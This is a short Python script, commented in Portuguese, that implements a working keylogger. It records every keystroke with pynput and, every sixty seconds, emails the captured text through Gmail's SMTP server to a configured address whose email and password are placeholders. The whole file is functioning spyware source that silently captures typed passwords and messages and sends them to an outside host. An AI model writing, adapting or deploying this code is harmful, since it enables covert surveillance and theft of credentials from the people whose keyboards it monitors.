from pynput import keyboard
import smtplib
from email.mime.text import MIMEText
from threading import Timer

log = ""

# configuração de email
email_origem = "emailteste@gmail.com"
email_destino = 'emailteste@gmail.com'
senha_email = 'AAAAAAAAAAAAAAAAAAAAAAA'

def enviar_email():
    global log
    if log:
        msg = MIMEText(log)
        msg['SUBJECT'] = "Dados capturados pelo Keylogger"
        msg['FROM'] = email_origem
        msg['To'] = email_destino
        try:
            server = smtplib.SMTP("smtp.gmail.com",587)
            server.starttls()
            server.login(email_origem, senha_email)
            server.send_message(msg)
            server.quit()
        except Exception as e:
            print("Erro ao enviar ", e)
    log = ""
    Timer(60, enviar_email).start()

def on_press(key):
    global log
    try:
        log+= key.char
    except AttributeError:
        if key == keyboard.Key.space:
            log+= " "
        elif key == keyboard.Key.enter:
            log+= "\n"
        elif key == keyboard.Key.backspace:
          log+= "[<]"
        else:
            pass

with keyboard.Listener(on_press=on_press) as listener:
    enviar_email()
    listener.join()